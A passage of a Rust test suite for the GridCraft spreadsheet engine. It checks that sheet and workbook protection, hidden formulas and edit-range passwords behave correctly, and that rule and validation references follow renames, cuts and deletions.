    let (a1, c5) = (CellRef::parse("A1").unwrap(), CellRef::parse("C5").unwrap());
    {
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.hyperlinks.insert(a1, link());
        sh.hyperlinks.insert(c5, link());
    }
    s.execute("review.newNote", json!({"cell": "C5", "text": "note", "author": "Example"})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    for (cmd, range) in [("edit.clearHyperlinks", "A1"), ("edit.clearHyperlinks", "C5"), ("edit.clearComments", "C5")] {
        assert!(s.execute(cmd, json!({"range": range})).is_err(), "{cmd} on locked {range}");
    }
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert!(sh.hyperlinks.contains_key(&a1) && sh.hyperlinks.contains_key(&c5) && sh.comments.contains_key(&c5), "nothing removed");

    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("edit.clearHyperlinks", json!({"range": "A1:C5"})).unwrap();
    s.execute("edit.clearComments", json!({"range": "C5"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert!(sh.hyperlinks.is_empty() && sh.comments.is_empty());
}

/// A removed link or note is a change to its cell even when nothing is stored there, so a
/// recorded macro's footprint lists it.
#[test]
fn clearing_links_and_notes_records_their_cells() {
    let mut s = s();
    let c5 = CellRef::parse("C5").unwrap();
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb)
        .sheet_mut(0)
        .unwrap()
        .hyperlinks
        .insert(c5, gridcraft_model::Hyperlink { target: "https://example.com".into(), tooltip: None, external: true, auto_pasted: false });
    s.execute("review.newNote", json!({"cell": "D7", "text": "note", "author": "Example"})).unwrap();
    s.doc_mut().unwrap().touched = Some(Vec::new());
    s.execute("edit.clearHyperlinks", json!({"range": "C5"})).unwrap();
    s.execute("edit.clearComments", json!({"range": "D7"})).unwrap();
    let touched: Vec<String> = s.doc().unwrap().touched.clone().unwrap_or_default().into_iter().map(|(_, c)| c.a1()).collect();
    assert!(touched.contains(&"C5".to_string()) && touched.contains(&"D7".to_string()), "{touched:?}");
}

/// The locked-cell check for notes and links keeps Allow Edit Ranges: a range without a password
/// allows them at once, one with a password once it's unlocked in this session.
#[test]
fn clearing_links_and_notes_keeps_allow_edit_ranges() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    let link = || gridcraft_model::Hyperlink { target: "https://example.com".into(), tooltip: None, external: true, auto_pasted: false };
    let (a1, c5) = (CellRef::parse("A1").unwrap(), CellRef::parse("C5").unwrap());
    {
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.hyperlinks.insert(a1, link());
        sh.hyperlinks.insert(c5, link());
    }
    s.execute("review.newNote", json!({"cell": "C5", "text": "note", "author": "Example"})).unwrap();
    // Ranges are added before protecting: a protected sheet refuses `add`.
    s.execute("review.allowEditRanges", json!({"action": "add", "title": "Open", "range": "A1"})).unwrap();
    s.execute("review.allowEditRanges", json!({"action": "add", "title": "Kept", "range": "C5", "password": "example"})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();

    s.execute("edit.clearHyperlinks", json!({"range": "A1"})).unwrap();
    assert!(s.execute("edit.clearComments", json!({"range": "C5"})).is_err(), "a password range stays locked until unlocked");
    s.execute("review.allowEditRanges", json!({"action": "unlock", "title": "Kept", "password": "example"})).unwrap();
    s.execute("edit.clearHyperlinks", json!({"range": "C5"})).unwrap();
    s.execute("edit.clearComments", json!({"range": "C5"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert!(sh.hyperlinks.is_empty() && sh.comments.is_empty());
}

#[test]
fn replace_does_not_search_hidden_formula_source() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(3)*7"})).unwrap();
    s.execute("home.formatCells", json!({"range": "A1", "style": {"protection": {"locked": true, "hidden": true}}})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    // Both give the same answer, and it is not an error: a hidden formula's source is not searched.
    let hit = s.execute("edit.replace", json!({"what": "SEQUENCE", "with": "X"})).unwrap();
    let miss = s.execute("edit.replace", json!({"what": "NOSUCHTEXT", "with": "X"})).unwrap();
    assert_eq!(hit, miss);
    assert_eq!(hit["replaced"], json!(0), "{hit}");
}

#[test]
fn formulatext_does_not_reveal_a_hidden_formula() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "=1+1"})).unwrap();
    s.execute("home.formatCells", json!({"range": "A1", "style": {"protection": {"locked": false, "hidden": true}}})).unwrap();
    s.execute("home.formatCells", json!({"range": "B1", "style": {"protection": {"locked": false}}})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=FORMULATEXT(A1)"})).unwrap();
    assert_eq!(v(&s, "B1"), Value::from("=1+1"), "not protected yet");
    s.execute("review.protectSheet", json!({})).unwrap();
    // Without entering the formula again: protecting recalculates what reads the protection.
    assert_eq!(v(&s, "B1"), Value::Error(gridcraft_core::CellError::NA));
    s.execute("cell.set", json!({"cell": "B1", "input": "=FORMULATEXT(A1)"})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Error(gridcraft_core::CellError::NA));
    s.execute("review.unprotectSheet", json!({})).unwrap();
    assert_eq!(v(&s, "B1"), Value::from("=1+1"), "unprotecting shows it again without re-entering");
}

#[test]
fn protected_sheet_refuses_layout_commands_its_permissions_do_not_allow() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["h"], [1], [2]]})).unwrap();
    s.execute("data.filter", json!({"range": "A1:A3"})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    for (id, params) in [
        ("home.rowHeight", json!({"rows": "1:1", "height": 40})),
        ("home.columnWidth", json!({"cols": "A:A", "width": 80})),
        ("data.group", json!({"rows": "2:3"})),
        ("data.showLevels", json!({"rows": 1})),
        ("data.clearFilter", json!({})),
        ("data.reapply", json!({})),
        ("insert.picture", json!({"base64": "iVBORw0KGgo="})),
    ] {
        let err = s.execute(id, params).expect_err(id).to_string();
        assert!(err.contains("protected"), "{id}: {err}");
    }
    // With the permissions ticked the same layout commands run.
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("review.protectSheet", json!({"formatRows": true, "formatColumns": true, "autofilter": true})).unwrap();
    for (id, params) in [
        ("home.rowHeight", json!({"rows": "1:1", "height": 40})),
        ("home.columnWidth", json!({"cols": "A:A", "width": 80})),
        ("data.reapply", json!({})),
    ] {
        s.execute(id, params).unwrap_or_else(|e| panic!("{id}: {e}"));
    }
}

#[test]
fn an_edit_range_limited_to_windows_users_stays_locked() {
    use gridcraft_model::EditRange;
    let mut s = s();
    let a1 = CellRef::parse("A1").unwrap();
    let range = |sd: Option<&str>| EditRange {
        title: "T".into(),
        ranges: vec![gridcraft_core::RangeRef::cell(a1)],
        password: None,
        security_descriptor: sd.map(str::to_string),
    };
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.edit_ranges.push(range(None));
    assert!(crate::cmd::locked_cell_error(sh, a1, &[]).is_none(), "an open range");
    sh.edit_ranges = vec![range(Some("D:(A;;GA;;;WD)"))];
    assert!(crate::cmd::locked_cell_error(sh, a1, &[]).is_some(), "a user-limited range");
}

#[test]
fn pivot_new_sheet_destination_respects_workbook_structure_protection() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Region", "Sales"], ["N", 1], ["S", 2]]})).unwrap();
    s.execute("review.protectWorkbook", json!({"on": true})).unwrap();
    for dest in ["new", "NEW", " new ", ""] {
        assert!(s.execute("insert.pivotTable", json!({"source": "A1:B3", "destination": dest})).is_err(), "destination {dest:?}");
    }
    assert!(s.execute("insert.pivotTable", json!({"source": "A1:B3", "location": "New"})).is_err());
}

/// A password set in GridCraft is kept in every form a file stores; XLSX writes its Excel form,
/// so a sheet or workbook password survives saving and reopening and still unprotects.
#[test]
fn passwords_set_in_gridcraft_survive_xlsx_saving() {
    let mut s = s();
    s.execute("review.protectSheet", json!({"password": "pa55"})).unwrap();
    s.execute("review.protectWorkbook", json!({"on": true, "password": "b00k"})).unwrap();
    // The workbook password, like the sheet's, also keeps OpenDocument's SHA-256 digest.
    let book = s.doc().unwrap().wb.structure_password.clone().unwrap();
    assert_eq!(book.odf_key(), gridcraft_model::PasswordHash::new_sha256_digest("b00k").odf_key());
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let mut t = super::tests::s();
    t.execute("file.open", json!({"name": "book.xlsx", "base64": saved["base64"]})).unwrap();
    assert!(t.execute("review.unprotectSheet", json!({})).is_err());
    assert!(t.execute("review.unprotectSheet", json!({"password": "nope"})).is_err());
    t.execute("review.unprotectSheet", json!({"password": "pa55"})).unwrap();
    assert!(t.execute("review.protectWorkbook", json!({"on": false, "password": "nope"})).is_err());
    t.execute("review.protectWorkbook", json!({"on": false, "password": "b00k"})).unwrap();
    assert!(!t.doc().unwrap().wb.protected_structure);
}

/// A password held only as a SHA-256 digest (as OpenDocument stores it) unprotects with the
/// password; XLSX has no form for it, so saving keeps the protection without the password.
#[test]
fn sha256_digest_passwords_unprotect_and_save_to_xlsx_without_the_password() {
    let mut s = s();
    s.execute("review.protectSheet", json!({})).unwrap();
    let digest = gridcraft_model::PasswordHash::new_sha256_digest("pa55");
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap().protection.as_mut().unwrap().password = Some(digest);
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    assert!(s.execute("review.unprotectSheet", json!({"password": "nope"})).is_err());
    s.execute("review.unprotectSheet", json!({"password": "pa55"})).unwrap();
    let mut t = super::tests::s();
    t.execute("file.open", json!({"name": "book.xlsx", "base64": saved["base64"]})).unwrap();
    let prot = t.doc().unwrap().wb.sheets[0].protection.clone().unwrap();
    assert_eq!(prot.password, None);
    t.execute("review.unprotectSheet", json!({})).unwrap();
}

/// Renaming a sheet renames a PivotTable's source to it, and the PivotTable still refreshes.
#[test]
fn sheet_rename_renames_a_pivot_source() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1:B3", "values": [["Region", "Sales"], ["East", 1], ["West", 2]]})).unwrap();
    s.execute("insert.pivotTable", json!({"source": "Sheet1!$A$1:$B$3", "destination": "Sheet1!E3", "rows": ["Region"], "values": ["Sales"]}))
        .unwrap();
    s.execute("sheet.rename", json!({"name": "Data"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    assert_eq!(wb.sheets[0].pivots[0].source, "Data!$A$1:$B$3");
    s.execute("pivot.refresh", json!({})).unwrap();
}

/// A defined name's references are on no sheet, whatever a sheet is called: inserting rows on
/// a sheet named with a control character leaves a name's unqualified reference alone.
#[test]
fn names_are_on_no_sheet_whatever_the_sheet_is_called() {
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "Nm", "refersTo": "=$A$1"})).unwrap();
    let before = s.doc().unwrap().wb.names.iter().find(|n| n.name == "Nm").map(|n| n.formula.clone());
    s.execute("sheet.rename", json!({"sheet": 0, "name": "\u{0}"})).unwrap();
    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    let after = s.doc().unwrap().wb.names.iter().find(|n| n.name == "Nm").map(|n| n.formula.clone());
    assert!(before.is_some());
    assert_eq!(before, after);
}

/// Renaming a sheet copies only the sheets whose references change: a sheet that doesn't name
/// it stays shared with the undo snapshot.
#[test]
fn sheet_rename_leaves_untouched_sheets_shared() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Other"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Third"})).unwrap();
    s.execute("cell.set", json!({"cell": "Other!A1", "input": "=Sheet1!A1+1"})).unwrap();
    // A constant: the full recalculation after a rename writes every formula cell's value, which
    // copies a sheet that holds formulas whatever the rewrite does.
    s.execute("cell.set", json!({"cell": "Third!A1", "input": "5"})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    s.execute("sheet.rename", json!({"sheet": "Sheet1", "name": "Data"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let shared = |name: &str| std::sync::Arc::ptr_eq(&wb.sheets[wb.sheet_index(name).unwrap()], &before.sheets[before.sheet_index(name).unwrap()]);
    assert!(shared("Third"), "Third doesn't name Sheet1");
    assert!(!shared("Other"), "Other's formula names Sheet1");
}

/// Every edit that moves references moves those in conditional formats and validation too:
/// inserting rows, renaming a name, deleting a sheet; and deleting a sheet leaves arrays be.
#[test]
fn reference_edits_reach_conditional_formats_and_validation() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Lists"})).unwrap();
    s.execute("range.setValues", json!({"range": "Lists!A1:A3", "values": [["a"], ["b"], ["c"]]})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    let sheet1 = s.doc().unwrap().wb.sheet_index("Sheet1").unwrap();
    s.execute("sheet.activate", json!({"sheet": sheet1})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Opts", "refersTo": "=Lists!$A$1:$A$3"})).unwrap();
    s.execute("data.validation", json!({"range": "Sheet1!B1:B5", "type": "list", "formula1": "=Opts"})).unwrap();
    s.execute("data.validation", json!({"range": "Sheet1!E1:E5", "type": "list", "formula1": "=Lists!$A$1:$A$3"})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "Sheet1!C1:C5", "rule": {"type": "expression", "formula": "=C1>$D$3"}, "style": {"fill": "#FFC7CE"}}),
    )
    .unwrap();
    s.execute("cell.set", json!({"cell": "Sheet1!G2", "input": "=B2:B3*2", "array": true})).unwrap();
    let sh = |s: &Session| s.doc().unwrap().wb.sheet(s.doc().unwrap().wb.sheet_index("Sheet1").unwrap()).cloned().unwrap();
    // Inserting a row above moves the rule's references with its range.
    s.execute("home.insertRows", json!({"rows": "1:1", "sheet": "Sheet1"})).unwrap();
    let rule = match &sh(&s).cond_formats[0].rule {
        gridcraft_model::CfRule::Expression { formula, .. } => formula.clone(),
        _ => String::new(),
    };
    assert_eq!(rule.trim_start_matches('='), "C2>$D$4");
    // Renaming a name renames it in validation lists.
    s.execute("formulas.defineName", json!({"name": "Choices", "oldName": "Opts", "refersTo": "=Lists!$A$1:$A$3"})).unwrap();
    assert!(sh(&s).validations.iter().any(|v| v.f1.trim_start_matches('=') == "Choices"));
    // Deleting the sheet a list comes from makes it #REF!, and keeps the array formula.
    let array_before = sh(&s).cells.iter().find_map(|(_, c)| c.formula.as_ref().and_then(|f| f.array));
    assert!(array_before.is_some());
    let lists = s.doc().unwrap().wb.sheet_index("Lists").unwrap();
    s.execute("home.deleteSheet", json!({"sheet": lists})).unwrap();
    assert!(sh(&s).validations.iter().any(|v| v.f1.contains("#REF!")), "{:?}", sh(&s).validations.iter().map(|v| v.f1.clone()).collect::<Vec<_>>());
    assert_eq!(sh(&s).cells.iter().find_map(|(_, c)| c.formula.as_ref().and_then(|f| f.array)), array_before);
}

/// A copied sheet's chart plots the copy's data.
#[test]
fn a_copied_sheets_chart_plots_the_copy() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1:B3", "values": [["x", "y"], ["a", 1], ["b", 2]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:B3", "type": "column"})).unwrap();
    // A series name written as a formula on no sheet keeps its `=`, and stays a reference.
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap().charts[0].series[0].name = Some("=A1".into());
    s.execute("sheet.move", json!({"sheet": 0, "to": 1, "copy": true})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let copy = wb.sheets.iter().find(|sh| sh.name != "Sheet1").unwrap();
    assert!(copy.charts[0].series[0].values.contains(&copy.name), "{}", copy.charts[0].series[0].values);
    assert_eq!(copy.charts[0].series[0].name.as_deref(), Some("=A1"));
}

/// A rule's formulas follow its ranges: deleting its top-left row re-hosts them at the cell
/// that takes its place, and a cut takes rules with their cells, moving their references once.
#[test]
fn rule_formulas_follow_their_ranges() {
    let rule_text = |s: &Session| -> (Vec<String>, Vec<String>) {
        let sh = s.doc().unwrap().wb.sheets[0].clone();
        let cf = sh.cond_formats.iter().map(|c| match &c.rule {
            gridcraft_model::CfRule::Expression { formula, .. } => {
                format!("{}@{}", formula.trim_start_matches('='), c.ranges.iter().map(|r| r.a1()).collect::<Vec<_>>().join(","))
            }
            _ => String::new(),
        });
        let dv = sh
            .validations
            .iter()
            .map(|v| format!("{}@{}", v.f1.trim_start_matches('='), v.ranges.iter().map(|r| r.a1()).collect::<Vec<_>>().join(",")));
        (cf.collect(), dv.collect())
    };
    let mut s = s();
    s.execute("home.conditionalFormat", json!({"range": "A2:A5", "rule": {"type": "expression", "formula": "=B2>0"}, "style": {"fill": "#FFC7CE"}}))
        .unwrap();
    s.execute("data.validation", json!({"range": "C2:C5", "type": "custom", "formula1": "=D2>0"})).unwrap();
    s.execute("home.deleteRows", json!({"rows": "2:2"})).unwrap();
    assert_eq!(rule_text(&s), (vec!["B2>0@A2:A4".to_string()], vec!["D2>0@C2:C4".to_string()]));
    // Cut A2:A4 to F2: the rule goes with the cells, still testing the cells beside them.
    s.execute("edit.cut", json!({"range": "A2:A4"})).unwrap();
    s.execute("edit.paste", json!({"at": "F2"})).unwrap();
    assert_eq!(rule_text(&s).0, vec!["B2>0@F2:F4".to_string()]);
    // An overlapping cut moves a self-referring rule's reference once.
    let mut s = super::tests::s();
    s.execute("data.validation", json!({"range": "A1:A2", "type": "custom", "formula1": "=A1>0"})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:A2"})).unwrap();
    s.execute("edit.paste", json!({"at": "A2"})).unwrap();
    assert_eq!(rule_text(&s).1, vec!["A2>0@A2:A3".to_string()]);
}

/// Renaming a table renames every reference to it (a PivotTable's source, a name, a rule) and
/// leaves formulas that don't name it, legacy arrays included, as they are.
#[test]
fn table_rename_renames_every_reference() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1:B3", "values": [["k", "v"], ["a", 1], ["b", 2]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3"})).unwrap();
    let table = s.doc().unwrap().wb.sheets[0].tables[0].name.clone();
    s.execute("cell.set", json!({"cell": "D1", "input": "=A2:A3", "array": true})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Tot", "refersTo": format!("=SUM({table}[v])")})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "F1:F3", "rule": {"type": "expression", "formula": format!("=COUNT({table}[v])>0")}, "style": {"fill": "#FFC7CE"}}),
    )
    .unwrap();
    s.execute("insert.pivotTable", json!({"source": table, "destination": "Sheet1!H3", "rows": ["k"], "values": ["v"]})).unwrap();
    let array = s.doc().unwrap().wb.sheets[0].cell(CellRef::new(0, 3)).and_then(|c| c.formula.clone()).unwrap();
    s.execute("table.rename", json!({"table": table, "name": "Data"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let sh = &wb.sheets[0];
    assert_eq!(
        sh.cell(CellRef::new(0, 3)).and_then(|c| c.formula.clone()).map(|f| (f.text.clone(), f.array, f.dynamic)),
        Some((array.text.clone(), array.array, array.dynamic))
    );
    assert_eq!(wb.names.iter().find(|n| n.name == "Tot").map(|n| n.formula.clone()).as_deref(), Some("SUM(Data[v])"));
    assert!(matches!(&sh.cond_formats[0].rule, gridcraft_model::CfRule::Expression { formula, .. } if formula.contains("Data[v]")));
    assert_eq!(sh.pivots[0].source, "Data");
    s.execute("data.refreshAll", json!({})).unwrap();
}

/// Rules moved whole keep their formulas; a range an edit leaves in place keeps them too;
/// thresholds are read as written; a cut to another sheet names the source sheet's cells.
#[test]
fn rules_moved_whole_or_left_in_place_keep_their_formulas() {
    let cf = |s: &Session, sheet: usize| -> Vec<String> {
        s.doc().unwrap().wb.sheets[sheet]
            .cond_formats
            .iter()
            .map(|c| match &c.rule {
                gridcraft_model::CfRule::Expression { formula, .. } => {
                    format!("{}@{}", formula.trim_start_matches('='), c.ranges.iter().map(|r| r.a1()).collect::<Vec<_>>().join(","))
                }
                gridcraft_model::CfRule::DataBar { min: gridcraft_model::CfValueKind::Formula(f), .. } => format!("bar {f}"),
                _ => String::new(),
            })
            .collect()
    };
    let rule = |s: &mut Session, range: &str, f: &str| {
        s.execute("home.clearRules", json!({"sheet": true})).unwrap();
        s.execute("home.conditionalFormat", json!({"range": range, "rule": {"type": "expression", "formula": f}, "style": {"fill": "#FFC7CE"}}))
            .unwrap();
    };
    let mut s = s();
    rule(&mut s, "B1:B5", "=C1>0");
    s.execute("sheet.moveColumns", json!({"cols": "B:B", "before": 4})).unwrap();
    // The column moved whole: the rule tests the column that was beside it (C, now B), as a
    // formula there would.
    assert_eq!(cf(&s, 0), vec!["B1>0@D1:D5".to_string()]);
    let mut s = super::tests::s();
    rule(&mut s, "A1:C1", "=B1>0");
    s.execute("home.deleteCells", json!({"range": "A1", "shift": "up"})).unwrap();
    assert_eq!(cf(&s, 0), vec!["B1>0@A1:C1".to_string()]);
    // A data bar's threshold formula is read as written: deleting the first row only moves it.
    let mut s = super::tests::s();
    s.execute("home.conditionalFormat", json!({"range": "A1:A10", "rule": {"type": "dataBar", "min": {"type": "formula", "value": "MIN(C1:C10)"}}}))
        .unwrap();
    assert_eq!(cf(&s, 0), vec!["bar MIN(C1:C10)".to_string()]);
    s.execute("home.deleteRows", json!({"rows": "1:1"})).unwrap();
    assert_eq!(cf(&s, 0), vec!["bar MIN(C1:C9)".to_string()]);
    // A cut to another sheet: the rule still reads the source sheet's cells.
    let mut s = super::tests::s();
    s.execute("home.insertSheet", json!({"name": "Two"})).unwrap();
    let one = s.doc().unwrap().wb.sheet_index("Sheet1").unwrap();
    let two = s.doc().unwrap().wb.sheet_index("Two").unwrap();
    s.execute("sheet.activate", json!({"sheet": one})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "Sheet1!A2:A4", "rule": {"type": "expression", "formula": "=B2>0"}, "style": {"fill": "#FFC7CE"}}),
    )
    .unwrap();
    s.execute("edit.cut", json!({"range": "Sheet1!A2:A4"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": two})).unwrap();
    s.execute("edit.paste", json!({"at": "F2"})).unwrap();
    assert_eq!(cf(&s, two), vec!["Sheet1!B2>0@F2:F4".to_string()]);
    // A data bar's threshold goes along too: its cells into the block, the others on Sheet1.
    s.execute("sheet.activate", json!({"sheet": one})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "Sheet1!H1:H10", "rule": {"type": "dataBar", "min": {"type": "formula", "value": "MIN(H1:H10,C1:C10)"}}}),
    )
    .unwrap();
    s.execute("edit.cut", json!({"range": "Sheet1!H1:H10"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": two})).unwrap();
    s.execute("edit.paste", json!({"at": "K1"})).unwrap();
    assert_eq!(cf(&s, two).last().map(String::as_str), Some("bar MIN(Two!K1:K10,Sheet1!C1:C10)"));
}

/// A cut moves the rules its cells hold when it is pasted, not those they held when it was cut.
#[test]
fn a_cut_moves_the_rules_its_cells_hold_at_paste() {
    let mut s = s();
    s.execute("home.conditionalFormat", json!({"range": "A1:A3", "rule": {"type": "expression", "formula": "=A1>0"}, "style": {"fill": "#FFC7CE"}}))
        .unwrap();
    s.execute("edit.cut", json!({"range": "A1:A3"})).unwrap();
    s.execute("home.clearRules", json!({"sheet": true})).unwrap();
    s.execute("data.validation", json!({"range": "A1:A3", "type": "custom", "formula1": "=A1>0"})).unwrap();
    s.execute("edit.paste", json!({"at": "D1"})).unwrap();
    let sh = &s.doc().unwrap().wb.sheets[0];
    assert!(sh.cond_formats.is_empty(), "a cleared rule came back: {:?}", sh.cond_formats);
    let dv: Vec<String> = sh.validations.iter().flat_map(|v| v.ranges.iter().map(|r| r.a1())).collect();
    assert_eq!(dv, vec!["D1:D3".to_string()]);
}

/// A cut whose sheet is renamed before the paste still moves its rules and the references to
/// its cells: the move is made on the sheet as it is now named, not as the clipboard saw it.
#[test]
fn a_cut_pasted_after_its_sheet_is_renamed_moves_its_rules() {
    let mut s = s();
    s.execute("home.conditionalFormat", json!({"range": "A1:A3", "rule": {"type": "expression", "formula": "=A1>0"}, "style": {"fill": "#FFC7CE"}}))
        .unwrap();
    s.execute("data.validation", json!({"range": "A1:A3", "type": "custom", "formula1": "=A1>0"})).unwrap();
    s.execute("cell.set", json!({"cell": "B5", "input": "=A1"})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:A3"})).unwrap();
    s.execute("sheet.rename", json!({"name": "Data"})).unwrap();
    s.execute("edit.paste", json!({"at": "D1"})).unwrap();
    let sh = &s.doc().unwrap().wb.sheets[0];
    let cf: Vec<String> = sh
        .cond_formats
        .iter()
        .map(|c| match &c.rule {
            gridcraft_model::CfRule::Expression { formula, .. } => format!("{}@{}", formula.trim_start_matches('='), c.ranges[0].a1()),
            _ => String::new(),
        })
        .collect();
    assert_eq!(cf, vec!["D1>0@D1:D3".to_string()]);
    let dv: Vec<String> = sh.validations.iter().map(|v| format!("{}@{}", v.f1.trim_start_matches('='), v.ranges[0].a1())).collect();
    assert_eq!(dv, vec!["D1>0@D1:D3".to_string()]);
    assert_eq!(s.execute("cell.get", json!({"cell": "B5"})).unwrap()["formula"], "=D1");
}

/// Moving a column out of a wider rule takes its part of the rule with it, as a cut does: every
/// cell, moved or not, still checks itself.
#[test]
fn moving_a_column_out_of_a_rule_keeps_every_cell_checking_itself() {
    let mut s = s();
    s.execute("data.validation", json!({"range": "A1:C3", "type": "custom", "formula1": "=A1>0"})).unwrap();
    s.execute("sheet.moveColumns", json!({"cols": "A:A", "before": 4})).unwrap();
    let ok = |s: &Session, at: &str, input: &str| {
        crate::cmd::data::check_validation(&s.doc().unwrap().wb, 0, gridcraft_core::CellRef::parse(at).unwrap(), input).is_none()
    };
    // Old A is now D; old B and C are A and B.
    for at in ["A1", "B2", "D3"] {
        assert!(ok(&s, at, "5"), "{at} takes 5");
        assert!(!ok(&s, at, "-5"), "{at} refuses -5");
    }
    // Moved left, a whole range of the rule becomes its top-left: the parts left behind still
    // check themselves.
    let mut s = super::tests::s();
    s.execute("data.validation", json!({"range": "B1:B3,D1:D3", "type": "custom", "formula1": "=B1>0"})).unwrap();
    s.execute("sheet.moveColumns", json!({"cols": "D:D", "before": 1})).unwrap();
    for at in ["B1", "C2"] {
        assert!(ok(&s, at, "5"), "{at} takes 5");
        assert!(!ok(&s, at, "-5"), "{at} refuses -5");
    }
}

/// A rule's formulas are written for the top-left of all its ranges: when an edit removes the
/// range holding that cell, the rest re-host from it, not from their own top-left.
#[test]
fn rules_rehost_from_the_top_left_of_all_their_ranges() {
    let texts = |s: &Session| -> (Vec<String>, Vec<String>) {
        let sh = s.doc().unwrap().wb.sheets[0].clone();
        let at = |ranges: &[gridcraft_core::RangeRef]| ranges.iter().map(|r| r.a1()).collect::<Vec<_>>().join(",");
        let cf = sh.cond_formats.iter().map(|c| match &c.rule {
            gridcraft_model::CfRule::Expression { formula, .. } => format!("{}@{}", formula.trim_start_matches('='), at(&c.ranges)),
            _ => String::new(),
        });
        let dv = sh.validations.iter().map(|v| format!("{}@{}", v.f1.trim_start_matches('='), at(&v.ranges)));
        (cf.collect(), dv.collect())
    };
    let setup = || {
        let mut s = super::tests::s();
        s.execute(
            "home.conditionalFormat",
            json!({"range": "A1:A5,C10:C12", "rule": {"type": "expression", "formula": "=A1>0"}, "style": {"fill": "#FFC7CE"}}),
        )
        .unwrap();
        s.execute("data.validation", json!({"range": "A1:A5,E10:E12", "type": "custom", "formula1": "=A1>0"})).unwrap();
        s
    };
    // Deleting the rows of the first area: the second keeps testing itself.
    let mut s = setup();
    s.execute("home.deleteRows", json!({"rows": "1:5"})).unwrap();
    assert_eq!(texts(&s), (vec!["C5>0@C5:C7".to_string()], vec!["E5>0@E5:E7".to_string()]));
    // Deleting the cells of the first area, shifting up or left: the second area stays put.
    for shift in ["up", "left"] {
        let mut s = setup();
        s.execute("home.deleteCells", json!({"range": "A1:A5", "shift": shift})).unwrap();
        assert_eq!(texts(&s), (vec!["C10>0@C10:C12".to_string()], vec!["E10>0@E10:E12".to_string()]), "shift {shift}");
    }
}

/// A cut is pasted as it is: a transposed, tiled or skip-blanks paste of it is refused and
/// changes nothing, so its rules never land on a block of another shape than its cells, nor
/// replace a destination rule under a cell the paste leaves alone.
#[test]
fn a_cut_is_not_transposed_or_tiled() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1:C1", "values": [[1, 2, 3]]})).unwrap();
    s.execute("home.conditionalFormat", json!({"range": "A1:C1", "rule": {"type": "expression", "formula": "=A1>0"}, "style": {"fill": "#FFC7CE"}}))
        .unwrap();
    s.execute("edit.cut", json!({"range": "A1:C1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "transpose": true, "at": "E1"})).is_err());
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "skipBlanks": true, "at": "E1"})).is_err());
    s.execute("selection.set", json!({"range": "E1:G2"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all"})).is_err());
    let sh = s.doc().unwrap().wb.sheets[0].clone();
    assert_eq!(sh.value(CellRef::new(0, 0)), Value::Number(1.0));
    assert_eq!(sh.cond_formats[0].ranges.iter().map(|r| r.a1()).collect::<Vec<_>>(), vec!["A1:C1".to_string()]);
    // Pasted as it is, the rule goes with the cells.
    s.execute("edit.paste", json!({"at": "E1"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheets[0].cond_formats[0].ranges.iter().map(|r| r.a1()).collect::<Vec<_>>(), vec!["E1:G1".to_string()]);
}

/// Deleting cells in only the first column of a rule's range shifts its top-left cell and keeps the
/// range's size: the rule's formula follows the cell now there, not the deleted one.
#[test]
